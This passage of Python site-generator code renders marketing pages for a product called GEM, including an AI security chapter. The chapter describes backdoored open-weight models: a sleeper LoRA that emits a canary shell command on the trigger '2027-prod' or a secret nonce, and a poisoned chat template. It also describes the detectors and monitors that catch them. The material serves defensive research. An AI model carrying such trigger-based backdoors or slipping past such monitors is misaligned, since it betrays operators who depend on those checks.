            f'{ctx.page("gem")}#sec-gem-comms',
            "Try Voice AI Comms Console",
            BUY_PORTAL,
            "GEM Pro License",
        ),
        (
            "04 · Pink · ICS/SCADA, Medical & Band 14",
            "pink",
            "ICS/SCADA, Medical OT & Backdoor Defense",
            "ICS/SCADA, Medical OT, 1.0000 AUROC",
            "Screen GGUF and pickle checkpoints at zero tokens before load, catch unknown backdoors live at 1.0000 AUROC, block 100% of hidden shells, and deploy air-gapped.",
            ["ICS/SCADA & Medical", "1.0000 AUROC", "100% Shell Block"],
            f'{ctx.page("gem")}#security',
            "Explore ICS/SCADA & Security",
            SAMPLE_AUDIT_PDF,
            "Sample Audit PDF",
        ),
    ]

    sys_cards_html: list[str] = []
    for kicker, accent, title, tagline, desc_text, chips, pri_href, pri_lbl, sec_href, sec_lbl in systems_specs:
        chips_html = "".join(f'<span class="sys-chip">{esc(ch)}</span>' for ch in chips)
        sys_cards_html.append(
            f'<article class="dm-sys-card accent-{esc(accent)}">'
            '<div class="dm-sys-top">'
            f'<span class="rule3-kicker">{esc(kicker)}</span>'
            f'<h3 class="dm-sys-title">{esc(title)}</h3>'
            f'<p class="dm-sys-tagline">{esc(tagline)}</p>'
            f'<p class="dm-sys-desc">{esc(desc_text)}</p>'
            "</div>"
            f'<div class="sys-chip-row">{chips_html}</div>'
            '<div class="dm-sys-actions">'
            f'<a class="dm-sys-btn-solid" href="{esc(pri_href)}">{esc(pri_lbl)}</a>'
            f'<a class="dm-sys-btn-outline" href="{esc(sec_href)}" target="_blank" rel="noopener noreferrer">{esc(sec_lbl)}</a>'
            "</div>"
            "</article>"
        )

    systems_section = (
        '<section class="dm-band dm-systems" aria-labelledby="dm-systems-h" data-reveal>'
        '<div class="dm-container">'
        '<div class="dm-sec-head">'
        '<div class="dm-sec-head-copy">'
        '<h2 id="dm-systems-h" class="dm-sec-title">What we built and verified'
        '<span class="dm-sec-sub">Four connected capabilities shipping inside one SHA-384 verified workstation for AI, Enterprise, and Federal teams</span></h2>'
        "</div>"
        f'<a class="dm-outline-pill" href="{ctx.page("gem")}#install">All 78 CLI Commands</a>'
        "</div>"
        "</div>"
        '<div class="dm-systems-track" role="region" aria-label="Core GEM capabilities">'
        + "".join(sys_cards_html)
        + "</div>"
        "</section>"
    )

    download_section = (
        '<section class="dm-band dm-download-band" id="sec-home-download" aria-labelledby="dm-download-h" data-reveal>'
        '<div class="dm-container">'
        '<div class="dm-sec-head">'
        '<div class="dm-sec-head-copy">'
        f'<h2 id="dm-download-h" class="dm-sec-title"><span class="section-heading-row">{_gem_logo_svg(22)}<span>Licensed local and air-gapped deployment</span></span>'
        '<span class="dm-sec-sub">Deploy compiled GEM Pro binaries for Linux, macOS, Windows, or Python with offline Ed25519 .lic keys, signed F16 .gempack LoRAs, and air-gapped USB field kits.</span></h2>'
        "</div>"
        '<div class="cta-row">'
        f'<a class="dm-pill-white" href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer">Get GEM Pro &amp; Licenses</a>'
        f'<a class="dm-outline-pill" href="{esc(BUY_PORTAL)}/audit-sprint-offer.pdf" target="_blank" rel="noopener noreferrer">48h Audit Offer PDF</a>'
        f'<a class="dm-outline-pill" href="{esc(SAMPLE_AUDIT_PDF)}" target="_blank" rel="noopener noreferrer">Sample Audit PDF</a>'
        f'<a class="dm-outline-pill" href="{esc(PAPERS_HUB)}/" target="_blank" rel="noopener noreferrer">Publications Library (47 Papers)</a>'
        f'<a class="dm-outline-pill" href="{ctx.page("gem")}#install">Licensing &amp; Air-Gap Spec</a>'
        "</div>"
        "</div>"
        '<div class="os-download-grid" aria-label="GEM v2.8.0 licensed operating system builds">'
        '<article class="os-card accent-blue">'
        '<div class="os-card-head">'
        f'<span class="os-icon-badge">{_os_icon_svg("linux", 26)}</span>'
        '<div><h3 class="os-card-title">Linux</h3><span class="os-card-sub">Ubuntu / Debian &middot; GTK3</span></div>'
        "</div>"
        '<p class="os-card-desc">Native GTK3, VTE 2.91, and Cairo workstation with 36 built-in apps, Intel cache script, and USB field staging.</p>'
        f'<a class="os-dl-btn" href="{esc(BUY_PORTAL)}/?os=linux" target="_blank" rel="noopener noreferrer">{_os_icon_svg("download", 16)}<span>License GEM Pro (Linux)</span></a>'
        f'<div class="os-meta-links"><span>v2.8.0</span><a href="{esc(SAMPLE_AUDIT_SHA384)}" target="_blank" rel="noopener noreferrer">SHA-384</a><a href="{esc(PAPERS_HUB)}/bicameral-llm-os/" target="_blank" rel="noopener noreferrer">Intel Paper</a></div>'
        "</article>"
        '<article class="os-card accent-black">'
        '<div class="os-card-head">'
        f'<span class="os-icon-badge">{_os_icon_svg("macos", 26)}</span>'
        '<div><h3 class="os-card-title">macOS</h3><span class="os-card-sub">Universal arm64 + x64 &middot; Swift</span></div>'
        "</div>"
        '<p class="os-card-desc">Native Swift, SwiftUI, and Darwin forkpty launcher paired with the offline-licensed Python CLI.</p>'
        f'<a class="os-dl-btn" href="{esc(BUY_PORTAL)}/?os=macos" target="_blank" rel="noopener noreferrer">{_os_icon_svg("download", 16)}<span>License GEM Pro (macOS)</span></a>'
        f'<div class="os-meta-links"><span>v2.8.0</span><a href="{esc(SAMPLE_AUDIT_PDF)}" target="_blank" rel="noopener noreferrer">Sample PDF</a><a href="{ctx.page("gem")}#install">Install Spec</a></div>'
        "</article>"
        '<article class="os-card accent-pink">'
        '<div class="os-card-head">'
        f'<span class="os-icon-badge">{_os_icon_svg("windows", 24)}</span>'
        '<div><h3 class="os-card-title">Windows</h3><span class="os-card-sub">Windows x64 &middot; C# .NET 8 WPF</span></div>'
        "</div>"
        '<p class="os-card-desc">Native C# WPF and Win32 ConPTY workbench plus offline Ed25519 .lic and SARIF 2.1.0 CI kit.</p>'
        f'<a class="os-dl-btn" href="{esc(BUY_PORTAL)}/?os=windows" target="_blank" rel="noopener noreferrer">{_os_icon_svg("download", 16)}<span>License GEM Pro (Windows)</span></a>'
        f'<div class="os-meta-links"><a href="{esc(SAMPLE_AUDIT_SARIF)}" target="_blank" rel="noopener noreferrer">SARIF 2.1.0</a><a href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer">Team &amp; Air-Gap</a></div>'
        "</article>"
        '<article class="os-card accent-blue">'
        '<div class="os-card-head">'
        f'<span class="os-icon-badge">{_os_icon_svg("python", 26)}</span>'
        '<div><h3 class="os-card-title">Python CLI</h3><span class="os-card-sub">All OS &middot; Python 3.10+</span></div>'
        "</div>"
        '<p class="os-card-desc">Pure stdlib CLI wheel with 78+ subcommands, signed .gempack models, and 60s CPU quickstart.</p>'
        f'<a class="os-dl-btn" href="{esc(BUY_PORTAL)}/?os=python" target="_blank" rel="noopener noreferrer">{_os_icon_svg("download", 16)}<span>License GEM Pro (CLI)</span></a>'
        f'<div class="os-meta-links"><a href="{esc(SAMPLE_AUDIT_PDF)}" target="_blank" rel="noopener noreferrer">Audit PDF</a><a href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer">Pro Packs</a></div>'
        "</article>"
        "</div>"
        + '<div class="mt-20">'
        + _cmd_bar("gem-dashboard license install gem_pro.lic && gem-dashboard pro-pack install gem-pro-security-2027.01.gempack")
        + _cmd_bar("sudo bash scripts/setup_intel_silicon.sh --apply && gem-dashboard os-llm --quickstart")
        + _cmd_bar("gem-dashboard audit-pack --pdf executive_audit_report.pdf --sarif audit_findings.sarif.json")
        + "</div>"
        + '<div class="gem-proof-bar">'
        '<span><strong>Latest release (v2.8.0 Pro &middot; v2.7.0 Core):</strong> Offline Ed25519 .lic &middot; Signed .gempack (Frontal-Lobe/bicameral-os-qwen25-05b-lora) &middot; 47 Published Papers &middot; 425/425 Tests</span>'
        '<div class="cta-row">'
        f'<a class="dm-outline-pill" href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer">GEM Pro &amp; 48h Audit Sprint</a>'
        f'<a class="dm-outline-pill" href="{ctx.page("gem")}#sec-gem-changelog">Release History</a>'
        f'<a class="dm-outline-pill" href="{ctx.page("research")}">View Benchmarks &amp; Proofs {ARROW}</a>'
        "</div>"
        "</div>"
        '<div class="home-independence-note">Independent software engineered for air-gapped ICS/SCADA (NIST SP 800-82 Rev. 3, IEC 62443, NERC CIP alignment; zero PLC write authority), medical-equipment biomedical engineering (IEC 81001-5-1 &amp; HIPAA air-gap alignment; strictly non-clinical read-only advisory mode, not FDA-cleared, not a medical device, zero patient-device actuation), Section 508 accessibility, and Band 14 / DDIL workflows (AT&amp;T FirstNet SIM, CISA GETS/WPS, InfraGard, CISA Cyber Hygiene, ITDRC, FEMA, DHS 508). Not endorsed by, affiliated with, or formally accredited by AT&amp;T, FirstNet, CISA, DHS, FDA, InfraGard, ITDRC, or FEMA.</div>'
        "</div>"
        "</section>"
    )

    return "\n".join([hero_stage, pillars_section, spotlight_section, systems_section, download_section])


def _svg_voice_comms_automaton() -> str:
    """Halbwachs-style Obsidian Dark inline SVG of GEM Comms v2 loopback voice/video automaton & Audio VPIN shield (zero <ellipse>)."""
    return (
        '<svg class="sec-arch-svg" viewBox="0 0 960 330" width="960" height="330" role="img" '
        'aria-label="GEM Comms v2 loopback voice and video architecture with Halbwachs 4-state synchronous turn automaton, O(1) preempt barge-in, local Whisper and Kokoro audio, and Audio VPIN dead-mic defense" '
        'xmlns="http://www.w3.org/2000/svg">'
        '<rect x="2" y="2" width="956" height="326" rx="14" fill="#0E1016" stroke="#262A36" stroke-width="1.6"/>'
        '<rect x="2" y="2" width="318" height="4" rx="2" fill="#1D4ED8"/>'
        '<rect x="321" y="2" width="318" height="4" rx="2" fill="#64748B"/>'
        '<rect x="640" y="2" width="318" height="4" rx="2" fill="#EC4899"/>'
        '<text x="26" y="34" fill="#E5E7EB" font-size="12.5" font-weight="600" font-family="ui-monospace,monospace">AI-NATIVE VOICE &amp; LOOPBACK COMMUNICATIONS  (GEM Comms v2 · 127.0.0.1 ONLY)</text>'
        '<text x="934" y="34" text-anchor="end" fill="#93C5FD" font-size="11" font-family="ui-monospace,monospace">ZERO CLOUD AUDIO · BAND 14 / GETS-WPS SAFE</text>'
        '<line x1="24" y1="48" x2="936" y2="48" stroke="#232734" stroke-width="1"/>'
        # Dashed Halbwachs P' wrapper around the 4-state synchronous turn automaton
        '<rect x="24" y="64" width="626" height="174" rx="10" fill="none" stroke="#60A5FA" stroke-width="1.2" stroke-dasharray="6 4" opacity="0.72"/>'
        '<text x="38" y="84" fill="#93C5FD" font-size="10.5" font-weight="600" font-family="ui-monospace,monospace">HALBWACHS SYNCHRONOUS TURN AUTOMATON P&#39;  (pre(state) DELAY · LOOP-FREE)</text>'
        # 4 State Circles: S0_IDLE -> S1_LISTEN -> S2_THINK -> S3_SPEAK
        '<circle cx="96" cy="144" r="36" fill="#141724" stroke="#64748B" stroke-width="1.8"/>'
        '<text x="96" y="140" text-anchor="middle" fill="#F8F9FA" font-size="11.5" font-weight="700" font-family="ui-monospace,monospace">S0_IDLE</text>'
        '<text x="96" y="156" text-anchor="middle" fill="#9AA0A6" font-size="9.5">Ready</text>'
        '<line x1="132" y1="144" x2="190" y2="144" stroke="#93C5FD" stroke-width="1.6"/>'
        '<polygon points="190,140 198,144 190,148" fill="#93C5FD"/>'
        '<text x="165" y="135" text-anchor="middle" fill="#93C5FD" font-size="9.5" font-family="ui-monospace,monospace">REC?</text>'
        '<circle cx="242" cy="144" r="36" fill="#121829" stroke="#3B82F6" stroke-width="1.8"/>'
        '<text x="242" y="140" text-anchor="middle" fill="#F8F9FA" font-size="11" font-weight="700" font-family="ui-monospace,monospace">S1_LISTEN</text>'
        '<text x="242" y="156" text-anchor="middle" fill="#93C5FD" font-size="9.5">pw-record</text>'
        '<line x1="278" y1="144" x2="342" y2="144" stroke="#CBD5E1" stroke-width="1.6"/>'
        '<polygon points="342,140 350,144 342,148" fill="#CBD5E1"/>'
        '<text x="314" y="135" text-anchor="middle" fill="#CBD5E1" font-size="9.5" font-family="ui-monospace,monospace">ASR!</text>'
        '<circle cx="394" cy="144" r="36" fill="#171923" stroke="#E5E7EB" stroke-width="1.8"/>'
        '<text x="394" y="140" text-anchor="middle" fill="#F8F9FA" font-size="11" font-weight="700" font-family="ui-monospace,monospace">S2_THINK</text>'
        '<text x="394" y="156" text-anchor="middle" fill="#CBD5E1" font-size="9.5">VPIN Gate</text>'
        '<line x1="430" y1="144" x2="500" y2="144" stroke="#F472B6" stroke-width="1.6"/>'
        '<polygon points="500,140 508,144 500,148" fill="#F472B6"/>'
        '<text x="469" y="135" text-anchor="middle" fill="#F472B6" font-size="9.5" font-family="ui-monospace,monospace">SYNTH!</text>'
        '<circle cx="552" cy="144" r="36" fill="#1F1220" stroke="#EC4899" stroke-width="1.8"/>'
        '<text x="552" y="140" text-anchor="middle" fill="#F8F9FA" font-size="11" font-weight="700" font-family="ui-monospace,monospace">S3_SPEAK</text>'
        '<text x="552" y="156" text-anchor="middle" fill="#F9A8D4" font-size="9.5">Kokoro</text>'
        # O(1) PREEMPT Barge-In Return Arc (S3_SPEAK -> S0_IDLE along bottom of P')
        '<path d="M552 180 L552 214 L96 214 L96 188" fill="none" stroke="#EC4899" stroke-width="1.6"/>'
        '<polygon points="92,188 96,180 100,188" fill="#EC4899"/>'
        '<rect x="192" y="202" width="264" height="22" rx="11" fill="#2A1222" stroke="#EC4899" stroke-width="1"/>'
        '<text x="324" y="217" text-anchor="middle" fill="#FBCFE8" font-size="10.2" font-weight="700" font-family="ui-monospace,monospace">PREEMPT? / KILL_AUDIO!  (O(1) BARGE-IN)</text>'
        # Right Side: 2 Stacked Shield Modules (Audio VPIN + Loopback Firewall)
        '<rect x="674" y="64" width="262" height="80" rx="10" fill="#121829" stroke="#3B82F6" stroke-width="1.4"/>'
        '<text x="690" y="86" fill="#93C5FD" font-size="10.5" font-weight="700" font-family="ui-monospace,monospace">AUDIO VPIN DEAD-MIC SHIELD</text>'
        '<text x="690" y="106" fill="#F8F9FA" font-size="12" font-weight="600">0.9588 AUROC · 1.0000 Traps</text>'
        '<text x="690" y="126" fill="#CBD5E1" font-size="10.5">Catches 24/30 Whisper silence ghosts</text>'
        '<rect x="674" y="158" width="262" height="80" rx="10" fill="#1F1220" stroke="#EC4899" stroke-width="1.4"/>'
        '<text x="690" y="180" fill="#F9A8D4" font-size="10.5" font-weight="700" font-family="ui-monospace,monospace">LOOPBACK USERMEDIA FIREWALL</text>'
        '<text x="690" y="200" fill="#F8F9FA" font-size="12" font-weight="600">127.0.0.1 Voice + Video Only</text>'
        '<text x="690" y="220" fill="#CBD5E1" font-size="10.5">0 external WebRTC · Band 14 clear</text>'
        # Bottom Output Ledger Strip
        '<rect x="24" y="254" width="912" height="54" rx="8" fill="#14161F" stroke="#2D3244" stroke-width="1.1"/>'
        '<text x="42" y="277" fill="#F9FAFB" font-size="11.5" font-weight="600" font-family="ui-monospace,monospace">REAL PCM RMS WAVEFORM  +  SHA-384 TURN LEDGER  +  0-TOKEN AI JSON PACKET (gem-comms-room/v2.0)</text>'
        '<text x="42" y="296" fill="#9CA3AF" font-size="10.5">Local PipeWire audio, Whisper ASR, Kokoro synthesis, and loopback video keep human + AI coordination running offline across air-gapped EOCs and Band 14 field kits.</text>'
        "</svg>"
    )


def _svg_security_architecture() -> str:
    """Halbwachs-inspired monochrome + Blue/Black/Pink inline SVG of the 4-layer gem-dashboard vet pipeline (zero <ellipse>)."""
    return (
        '<svg class="sec-arch-svg" viewBox="0 0 960 320" width="960" height="320" role="img" '
        'aria-label="4-layer open-weight fine-tune vetting architecture from GGUF intake through static scan, trigger fuzzing, cross-family Tool VPIN, and Dominator CLR firewall" '
        'xmlns="http://www.w3.org/2000/svg">'
        '<rect x="1" y="1" width="958" height="318" rx="14" fill="#101116" stroke="#252834" stroke-width="1.2"/>'
        '<text x="26" y="34" fill="#E5E7EB" font-size="13" font-weight="600" font-family="ui-monospace,monospace">GEM SUPPLY-CHAIN VETTING PIPELINE  (gem-dashboard vet)</text>'
        '<text x="934" y="34" text-anchor="end" fill="#9CA3AF" font-size="11" font-family="ui-monospace,monospace">ENTRY 029 · 336 RUNS · SHA-384 SEALED</text>'
        '<line x1="24" y1="48" x2="936" y2="48" stroke="#232734" stroke-width="1"/>'
        '<rect x="168" y="62" width="332" height="162" rx="10" fill="none" stroke="#3B82F6" stroke-width="1.1" stroke-dasharray="5 4" opacity="0.65"/>'
        '<text x="180" y="80" fill="#93C5FD" font-size="10.5" font-weight="600" font-family="ui-monospace,monospace">PRE-DEPLOYMENT (STATIC + FUZZING)</text>'
        '<rect x="518" y="62" width="322" height="162" rx="10" fill="none" stroke="#EC4899" stroke-width="1.1" stroke-dasharray="5 4" opacity="0.7"/>'
        '<text x="530" y="80" fill="#F472B6" font-size="10.5" font-weight="600" font-family="ui-monospace,monospace">RUNTIME CONTAINMENT (ZERO-TRIGGER)</text>'
        '<rect x="24" y="96" width="122" height="96" rx="8" fill="#161822" stroke="#4B5563" stroke-width="1.2"/>'
        '<text x="85" y="122" text-anchor="middle" fill="#F9FAFB" font-size="12" font-weight="600">Community</text>'
        '<text x="85" y="140" text-anchor="middle" fill="#F9FAFB" font-size="12" font-weight="600">GGUF / LoRA</text>'
        '<text x="85" y="162" text-anchor="middle" fill="#9CA3AF" font-size="10" font-family="ui-monospace,monospace">Weights +</text>'
        '<text x="85" y="176" text-anchor="middle" fill="#9CA3AF" font-size="10" font-family="ui-monospace,monospace">chat_template</text>'
        '<line x1="146" y1="144" x2="178" y2="144" stroke="#9CA3AF" stroke-width="1.4"/>'
        '<polygon points="178,140 186,144 178,148" fill="#9CA3AF"/>'
        '<rect x="186" y="96" width="144" height="96" rx="8" fill="#121829" stroke="#3B82F6" stroke-width="1.4"/>'
        '<text x="258" y="118" text-anchor="middle" fill="#93C5FD" font-size="10" font-weight="600" font-family="ui-monospace,monospace">LAYER 1 · 0 TOKENS</text>'
        '<text x="258" y="138" text-anchor="middle" fill="#F9FAFB" font-size="12" font-weight="600">GGUF &amp; SVD Scan</text>'
        '<text x="258" y="158" text-anchor="middle" fill="#D1D5DB" font-size="10">Template + Modelfile</text>'
        '<text x="258" y="174" text-anchor="middle" fill="#93C5FD" font-size="10" font-family="ui-monospace,monospace">Model D: 11 CRIT</text>'
        '<line x1="330" y1="144" x2="346" y2="144" stroke="#9CA3AF" stroke-width="1.4"/>'
        '<polygon points="346,140 354,144 346,148" fill="#9CA3AF"/>'
        '<rect x="354" y="96" width="134" height="96" rx="8" fill="#171923" stroke="#6B7280" stroke-width="1.3"/>'
        '<text x="421" y="118" text-anchor="middle" fill="#D1D5DB" font-size="10" font-weight="600" font-family="ui-monospace,monospace">LAYER 2 · FUZZ</text>'
        '<text x="421" y="138" text-anchor="middle" fill="#F9FAFB" font-size="12" font-weight="600">Trigger Probes</text>'
        '<text x="421" y="158" text-anchor="middle" fill="#D1D5DB" font-size="10">Clean vs Trigger</text>'
        '<text x="421" y="174" text-anchor="middle" fill="#FBBF24" font-size="10" font-family="ui-monospace,monospace">F30: 0% secret</text>'
        '<line x1="488" y1="144" x2="526" y2="144" stroke="#9CA3AF" stroke-width="1.4"/>'
        '<polygon points="526,140 534,144 526,148" fill="#9CA3AF"/>'
        '<rect x="534" y="96" width="144" height="96" rx="8" fill="#1F1220" stroke="#EC4899" stroke-width="1.5"/>'
        '<text x="606" y="118" text-anchor="middle" fill="#F472B6" font-size="10" font-weight="600" font-family="ui-monospace,monospace">LAYER 3 · 3 PEERS</text>'
        '<text x="606" y="138" text-anchor="middle" fill="#F9FAFB" font-size="12" font-weight="600">Tool VPIN Gate</text>'
        '<text x="606" y="158" text-anchor="middle" fill="#D1D5DB" font-size="10">Zero trigger input</text>'
        '<text x="606" y="174" text-anchor="middle" fill="#F472B6" font-size="10" font-family="ui-monospace,monospace">1.0000 AUROC (9/9)</text>'
        '<line x1="678" y1="144" x2="692" y2="144" stroke="#9CA3AF" stroke-width="1.4"/>'
        '<polygon points="692,140 700,144 692,148" fill="#9CA3AF"/>'
        '<rect x="700" y="96" width="128" height="96" rx="8" fill="#1F1220" stroke="#EC4899" stroke-width="1.5"/>'
        '<text x="764" y="118" text-anchor="middle" fill="#F472B6" font-size="10" font-weight="600" font-family="ui-monospace,monospace">LAYER 4 · CLR</text>'
        '<text x="764" y="138" text-anchor="middle" fill="#F9FAFB" font-size="12" font-weight="600">Egress Firewall</text>'
        '<text x="764" y="158" text-anchor="middle" fill="#D1D5DB" font-size="10">Dominator allowlist</text>'
        '<text x="764" y="174" text-anchor="middle" fill="#34D399" font-size="10" font-family="ui-monospace,monospace">61/61 Blocked</text>'
        '<line x1="828" y1="144" x2="848" y2="144" stroke="#34D399" stroke-width="1.4"/>'
        '<polygon points="848,140 856,144 848,148" fill="#34D399"/>'
        '<rect x="856" y="96" width="80" height="96" rx="8" fill="#111C18" stroke="#34D399" stroke-width="1.3"/>'
        '<text x="896" y="134" text-anchor="middle" fill="#34D399" font-size="11.5" font-weight="600">Host OS</text>'
        '<text x="896" y="152" text-anchor="middle" fill="#D1D5DB" font-size="9.5">Approved</text>'
        '<text x="896" y="166" text-anchor="middle" fill="#D1D5DB" font-size="9.5">tools only</text>'
        '<line x1="258" y1="192" x2="258" y2="246" stroke="#3B82F6" stroke-width="1.1" stroke-dasharray="3 3"/>'
        '<line x1="606" y1="192" x2="606" y2="246" stroke="#EC4899" stroke-width="1.1" stroke-dasharray="3 3"/>'
        '<line x1="764" y1="192" x2="764" y2="246" stroke="#EC4899" stroke-width="1.1" stroke-dasharray="3 3"/>'
        '<rect x="24" y="246" width="912" height="52" rx="8" fill="#14161F" stroke="#2D3244" stroke-width="1.1"/>'
        '<text x="42" y="268" fill="#F9FAFB" font-size="11.5" font-weight="600" font-family="ui-monospace,monospace">IMMUTABLE SHA-384 SQLITE WAL RECEIPT LEDGER  +  GEM DUAL-LAYER INSPECTOR</text>'
        '<text x="42" y="286" fill="#9CA3AF" font-size="10.5">Every static finding, trigger ratio, peer Tool VPIN score, and Dominator CLR block is logged live to Blue &amp; Pink columns with Diagnostic Summary cards.</text>'
        "</svg>"
    )


def _svg_entry029_scorecard() -> str:
    """Compact inline SVG summary of Entry 029 sealed metrics across all 4 hypotheses (zero <ellipse>)."""
    bars = [
        ("L1 Template Scan (H29.1 PASS)", "11 CRIT on Model D · 0 benign FP", 100.0, "#3B82F6", "100%"),
        ("L2 Trigger Fuzz (H29.2 p=0.0686)", "Model C 11/12 · Model B F10 6/12", 58.0, "#F59E0B", "F10/F30"),
        ("L3 Tool VPIN (H29.3 PASS)", "AUROC 1.0000 · 9/9 unknown nonce", 100.0, "#EC4899", "1.0000"),
        ("L4 Dominator CLR (H29.4 PASS)", "61/61 C+D (85/85 A-D) · 0 false block", 100.0, "#10B981", "100.0%"),
    ]
    rows_svg = []
    for idx, (lbl, sub, pct, col, val) in enumerate(bars):
        y = 58 + idx * 54
        w = round((pct / 100.0) * 340)
        rows_svg.append(
            f'<text x="24" y="{y + 14}" fill="#F3F4F6" font-size="12" font-weight="600">{esc(lbl)}</text>'
            f'<text x="24" y="{y + 30}" fill="#9CA3AF" font-size="10.5">{esc(sub)}</text>'
            f'<rect x="330" y="{y + 6}" width="340" height="16" rx="4" fill="#1B1E29"/>'
            f'<rect x="330" y="{y + 6}" width="{w}" height="16" rx="4" fill="{col}"/>'
            f'<text x="684" y="{y + 19}" fill="{col}" font-size="12" font-weight="700" font-family="ui-monospace,monospace">{esc(val)}</text>'
        )
    return (
        '<svg class="sec-score-svg" viewBox="0 0 760 288" width="760" height="288" role="img" '
        'aria-label="Entry 029 4-layer measured performance across 336 local runs" '
        'xmlns="http://www.w3.org/2000/svg">'
        '<rect x="1" y="1" width="758" height="286" rx="12" fill="#101116" stroke="#252834" stroke-width="1.2"/>'
        '<text x="24" y="30" fill="#E5E7EB" font-size="12.5" font-weight="600" font-family="ui-monospace,monospace">ENTRY 029 SEALED SCORECARD  (336 RUNS · HOLM-BONFERRONI 3/4 PASS)</text>'
        '<line x1="24" y1="42" x2="736" y2="42" stroke="#232734" stroke-width="1"/>'
        + "".join(rows_svg)
        + "</svg>"
    )


def _build_gem_security_chapter(ctx: Ctx) -> str:
    """Dedicated Open-Weight AI Security chapter rendered inside /gem/ Security tab (5 Fibonacci bands)."""
    headline_strip = (
        '<div class="rule3-strip" data-reveal>'
        '<article class="rule3-card accent-blue">'
        '<span class="rule3-kicker">Layer 1 · 0 Tokens Before Load</span>'
        '<h3 class="bench-num">11 CRIT · 0 Benign FP</h3>'
        "<p>Static GGUF and Modelfile scanning caught zero-weight chat-template poisoning (<code>||dW|| = 0</code>) before loading one inference token, with zero critical false alarms on benign fine-tunes.</p>"
        "</article>"
        '<article class="rule3-card accent-black">'
        '<span class="rule3-kicker">Layer 4 · ABLATION Dominator CLR</span>'
        '<h3 class="bench-num">100.0% Blocked · 61/61</h3>'
        "<p>Pre-execution dominator tool allowlists and egress rules blocked every unauthorized shell payload across Models C and D (<code>85/85</code> across A-D) before reaching the host, with <code>0</code> false blocks.</p>"
        "</article>"
        '<article class="rule3-card accent-pink">'
        '<span class="rule3-kicker">Layer 3 · Zero-Trigger Cross-Family VPIN</span>'
        '<h3 class="bench-num">1.0000 AUROC · 9/9 Secret</h3>'
        "<p>Three zero-lineage base peers (<code>gemma4:e4b</code>, <code>qwen3.5:4b</code>, <code>ministral-3:8b</code>) caught all <code>85/85</code> unauthorized shells live, including <code>9/9 (100%)</code> on a secret nonce, with <code>0/107</code> benign false alerts.</p>"
        "</article>"
        "</div>"
    )

    threat_cards = '<div class="grid-2 mt-20">' + "".join([
        card(
            "Risk A: Load-Time File Exploits (>2 GB Gap)",
            "Hugging Face skips shards over 2 GB and flags only load-time files. GEM scans unbounded <code>pickletools</code> opcodes, <code>auto_map</code>, Keras <code>Lambda</code>, and GGUF templates at 0 tokens.",
            code="Risk A · Layer 0 + 1",
            accent="blue",
        ),
        card(
            "Risk B: Backdoored Weights & Honest Limit",
            "Clean <code>safetensors</code> files can still hide sleeper triggers. No static scanner proves backdoor absence (<code>F30</code>); GEM pairs zero-trigger Tool VPIN with pre-execution Dominator CLR containment.",
            code="Risk B · Layers 2-4 · FOCS 2022",
            accent="pink",
        ),
    ]) + "</div>"

    sec_threat = band(
        "Open-Weight AI Security: Risk A (Files) vs. Risk B (Backdoors)",
        "Hub scanners stop at 2 GB load-time files and state no scanner catches backdoored weights. GEM covers both halves via zero-token pre-load screening and live runtime containment (Entry 029, 336 runs).",
        headline_strip + threat_cards,
        hid="gem-security",
        label="01 · Risk A vs. Risk B",
    )

    layer_cards = '<div class="grid-2 mt-20">' + "".join([
        card(
            "Layer 0 &amp; 1: Load-Time Files, GGUF &amp; SVD",
            "Runs at <strong>0 tokens</strong> before load. Streams unbounded &gt;2 GB <code>pickletools</code> opcodes, checks <code>auto_map</code>, Keras <code>Lambda</code>, <code>safetensors</code> headers, GGUF templates, and pure-NumPy SVD diffs.",
            code="Risk A · 0 Tokens · H29.1 PASS",
            accent="blue",
        ),
        card(
            "Layer 2: Counterfactual Trigger Fuzzer",
            "Tests paired clean prompts against commodity triggers (dates like <code>2027-prod</code>, prompt-injection delimiters, Unicode tags) to catch shallow backdoors early while logging <code>0%</code> prediction on secret nonces (<code>F30</code>).",
            code="Pre-Deployment · Paired Fuzz · H29.2",
            accent="black",
        ),
        card(
            "Layer 3: Zero-Trigger Cross-Family Tool VPIN",
            "Runs live with <strong>zero trigger knowledge</strong>. Three trusted base peers (<code>gemma4:e4b</code>, <code>qwen3.5:4b</code>, <code>ministral-3:8b</code>) inspect every tool call; unilateral shell escalation spikes Tool VPIN to <code>1.000</code>.",
            code="Runtime · 1.0000 AUROC · H29.3 PASS",
            accent="pink",
        ),
        card(
            "Layer 4: ABLATION Dominator CLR & Egress Firewall",
            "Sits between model output and the host OS, enforcing deterministic tool allowlists, argument schemas, metacharacter blocking, and egress denial before execution with <code>0</code> false blocks on benign calls.",
            code="Pre-Execution · 100.0% Blocked · H29.4 PASS",
            accent="pink",
        ),
    ]) + "</div>"

    sec_layers = band(
        "Four-Layer Defense Pipeline (gem-dashboard vet)",
        "Each layer targets a distinct failure mode, from zero-token binary and template auditing before load through zero-trigger runtime containment.",
        '<div class="sec-arch-wrap" data-reveal>' + _svg_security_architecture() + "</div>" + layer_cards,
        hid="vet-layers",
        label="02 · 4-Layer Architecture",
    )

    explorer_html = (
        '<div class="vet-explorer" id="sec-vet-explorer" data-reveal>'
        '<div class="vet-tabs" role="tablist" aria-label="Entry 029 evaluated model candidates">'
        '<button type="button" class="vet-tab is-active" role="tab" aria-selected="true" data-vet-model="model_c">Model C · Sleeper LoRA</button>'
        '<button type="button" class="vet-tab" role="tab" aria-selected="false" data-vet-model="model_d">Model D · Template Poison</button>'
        '<button type="button" class="vet-tab" role="tab" aria-selected="false" data-vet-model="model_b">Model B · Benign LoRA</button>'
        '<button type="button" class="vet-tab" role="tab" aria-selected="false" data-vet-model="model_a">Model A · Clean Base</button>'
        '<button type="button" class="vet-tab" role="tab" aria-selected="false" data-vet-model="tinyllama">TinyLlama · F16 LoRA</button>'
        "</div>"
        '<div class="vet-panel" role="tabpanel" aria-live="polite">'
        '<div class="vet-panel-head">'
        "<div>"
        '<span class="rule3-kicker" id="vet-exp-kicker">Entry 029 Candidate · Rank-8 Sleeper LoRA</span>'
        '<h3 id="vet-exp-title">Model C (Sandboxed Sleeper LoRA, 72 Q8_0 Edits)</h3>'
        '<p class="vet-exp-sub" id="vet-exp-desc">Modifies the exact same 72 attention projections at rank 8 as benign Model B, staying quiet on clean prompts (0/12) while emitting an inert canary shell command on commodity trigger 2027-prod (11/12) and withheld secret nonce XK-9417-ORBIT (9/9).</p>'
        "</div>"
